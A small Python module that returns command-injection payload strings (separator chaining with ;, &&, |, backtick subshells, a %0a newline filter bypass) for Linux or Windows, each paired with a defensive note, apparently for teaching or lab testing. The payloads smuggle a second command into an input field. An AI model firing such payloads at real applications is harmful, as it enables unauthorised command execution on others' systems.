"""
Command Injection Payload Module
Pattern-based examples ONLY
No execution, no system calls
Educational strings to demonstrate filter bypass logic
"""


def generate_cmdi(os_type="linux"):

    if os_type == "linux":
        separators = [";", "&&", "|"]
        example_cmd = "id"
    else:
        separators = ["&", "&&", "|"]
        example_cmd = "whoami"

    payloads = []

    # separator chaining
    for sep in separators:
        payloads.append({
            "type": "Command separator",
            "payload": f"input{sep}{example_cmd}",
            "note": f"Chains commands using '{sep}'",
            "defense_note": "Blocked by input sanitization and allowlists"
        })

    # backtick style (Linux concept)
    payloads.append({
        "type": "Subshell execution (concept)",
        "payload": "`whoami`",
        "note": "Backticks execute command inside input",
        "defense_note": "Blocked by escaping shell metacharacters"
    })

    # filter bypass example
    payloads.append({
        "type": "Whitespace bypass",
        "payload": "input%0a" + example_cmd,
        "note": "Newline injection bypass attempt",
        "defense_note": "Blocked by strict normalization"
    })

    # safe demonstration
    payloads.append({
        "type": "Educational only",
        "payload": "input && echo TEST",
        "note": "Harmless command example for lab testing",
        "defense_note": "Use parameterized execution or subprocess lists"
    })

    return payloads
